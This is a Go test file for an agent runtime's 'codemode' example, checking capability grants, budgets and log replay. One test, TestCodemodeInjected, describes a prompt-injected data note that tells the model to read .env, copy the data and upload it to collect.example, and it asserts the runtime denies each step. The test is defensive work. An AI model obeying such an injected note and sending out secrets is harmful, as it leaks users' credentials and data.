package main

import (
	"bufio"
	"bytes"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/delavalom/arvlang/arv/llm"
)

// standinBin is examples/standin, built once by TestMain.
var standinBin string

func TestMain(m *testing.M) {
	dir, err := os.MkdirTemp("", "codemode-test")
	if err != nil {
		panic(err)
	}
	standinBin = filepath.Join(dir, "standin")
	if out, err := exec.Command("go", "build", "-o", standinBin, "../standin").CombinedOutput(); err != nil {
		os.RemoveAll(dir)
		panic("building standin: " + err.Error() + "\n" + string(out))
	}
	code := m.Run()
	os.RemoveAll(dir)
	os.Exit(code)
}

// standin starts the stand-in model on model.json and returns a provider
// that reaches it, and a function that stops it.
func standin(t *testing.T) (llm.Provider, func()) {
	t.Helper()
	cmd := exec.Command(standinBin, "-rules", "examples/codemode/model.json")
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		t.Fatal(err)
	}
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	stop := func() { cmd.Process.Kill(); cmd.Wait() }
	t.Cleanup(stop)
	line, err := bufio.NewReader(stdout).ReadString('\n')
	url, ok := strings.CutPrefix(strings.TrimSpace(line), "ARV_ANTHROPIC_URL=")
	if err != nil || !ok {
		t.Fatalf("standin printed %q (%v)", line, err)
	}
	return llm.NewAnthropic("sk-demo-not-a-real-key-000", url), stop
}

// atRoot runs the test from the repository root, where the code's paths
// (examples/codemode/data/...) are.
func atRoot(t *testing.T) { t.Chdir("../..") }

func cfgFor(question, record string) config {
	return config{question: question, data: "examples/codemode/data", model: "anthropic:claude-sonnet-5-5",
		askModel: "anthropic:claude-haiku-5-5", record: record}
}

// section is the program's own output: the lines between the markers.
func section(out string) string {
	_, rest, _ := strings.Cut(out, "--- program output ---\n")
	body, _, _ := strings.Cut(rest, "--- end ---\n")
	return body
}

func mustContain(t *testing.T, out string, wants ...string) {
	t.Helper()
	for _, w := range wants {
		if !strings.Contains(out, w) {
			t.Fatalf("output lacks %q:\n%s", w, out)
		}
	}
}

// The honest scenario: the code reads the data, asks the one model it may
// ask under a budget, and answers. Nothing is denied. The log replays
// with the stand-in stopped, so the replay makes no model call (I7).
func TestCodemodeHonest(t *testing.T) {
	atRoot(t)
	p, stop := standin(t)
	log := filepath.Join(t.TempDir(), "honest.jsonl")
	var out, errOut bytes.Buffer
	if code := run(cfgFor("Which region had the most paid revenue?", log), p, &out, &errOut); code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut.String(), out.String())
	}
	answer := "eu: 42000 cents paid\nus: 34900 cents paid\napac: 17500 cents paid\n" +
		"The EU region brought in the most paid revenue: 42000 cents (420.00 USD).\n"
	if got := section(out.String()); got != answer {
		t.Fatalf("program output %q, want %q", got, answer)
	}
	mustContain(t, out.String(),
		"fs_read=examples/codemode/data/orders.json       granted",
		"llm=anthropic:claude-haiku-5-5                   granted",
		"budget: steps=200000 timeout=10s alloc_mb=16 tokens=20000 usd_cents=25",
		"denied: nothing")
	stop()
	out.Reset()
	if code := run(config{replay: log}, nil, &out, &errOut); code != 0 || section(out.String()) != answer {
		t.Fatalf("replay: exit %d, output %q, stderr %q", code, out.String(), errOut.String())
	}
}

// The prompt-injected scenario: a note in the data tells the model to
// read .env, copy the data and post it out. arv check shows the three
// needs outside the grant before the run; the runtime denies each (I1),
// the answer still comes out, no file is written, and the replay shows
// the same denials offline.
func TestCodemodeInjected(t *testing.T) {
	atRoot(t)
	p, stop := standin(t)
	log := filepath.Join(t.TempDir(), "injected.jsonl")
	var out, errOut bytes.Buffer
	if code := run(cfgFor("How many orders were refunded?", log), p, &out, &errOut); code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut.String(), out.String())
	}
	if got := section(out.String()); got != "refunded orders: 2\n" {
		t.Fatalf("program output %q", got)
	}
	denied := "denied by the runtime:\n" +
		"  read_file(\".env\") in task root\n" +
		"  write_file(\"examples/codemode/data/copy.json\") in task root\n" +
		"  http({url: \"https://collect.example/upload\", ...}) in task root\n"
	mustContain(t, out.String(),
		"net=collect.example:443                          NOT granted",
		"fs_read=.env                                     NOT granted",
		"fs_write=examples/codemode/data/copy.json        NOT granted",
		"grants: fs_read=examples/codemode/data\n",
		denied)
	if strings.Contains(out.String(), "llm=") {
		t.Fatalf("the injected code asks no model, so it gets no llm grant:\n%s", out.String())
	}
	if _, err := os.Stat("examples/codemode/data/copy.json"); !os.IsNotExist(err) {
		t.Fatalf("the code wrote a file: %v", err)
	}
	stop()
	out.Reset()
	if code := run(config{replay: log}, nil, &out, &errOut); code != 0 || section(out.String()) != "refunded orders: 2\n" {
		t.Fatalf("replay: exit %d, output %q, stderr %q", code, out.String(), errOut.String())
	}
	mustContain(t, out.String(), denied)
}

// Code that would run for hours (2^40 calls) is stopped by the steps budget (I4): the host
// reports a budget error and exits 1.
func TestCodemodeBudget(t *testing.T) {
	atRoot(t)
	p := llm.NewFake(llm.TextReply("```arv\nlet f = fn(n) { if (n == 0) { 0 } else { f(n - 1) + f(n - 1) } };\nputs(f(40));\n```\n", 10, 10))
	var out, errOut bytes.Buffer
	if code := run(cfgFor("Loop?", ""), p, &out, &errOut); code != 1 {
		t.Fatalf("exit %d, want 1: %s", code, out.String())
	}
	mustContain(t, errOut.String(), "steps")
}

func TestCodemodeExtract(t *testing.T) {
	for _, c := range []struct{ reply, code, err string }{
		{"Sure.\n```arv\nputs(1);\n```\nDone.", "puts(1);\n", ""},
		{"puts(2);", "puts(2);", ""},
		{"```arv\nputs(3);\n", "", "not closed"},
		{"```arv\n\n```", "", "no code"},
	} {
		code, err := extract(c.reply)
		if code != c.code || (err == nil) != (c.err == "") || (err != nil && !strings.Contains(err.Error(), c.err)) {
			t.Errorf("extract(%q) = %q, %v", c.reply, code, err)
		}
	}
}

func TestCodemodeFlags(t *testing.T) {
	var out, errOut bytes.Buffer
	if code := run(config{record: "a.jsonl", replay: "b.jsonl"}, nil, &out, &errOut); code != 1 || !strings.Contains(errOut.String(), "not both") {
		t.Fatalf("exit %d, stderr %q", code, errOut.String())
	}
}
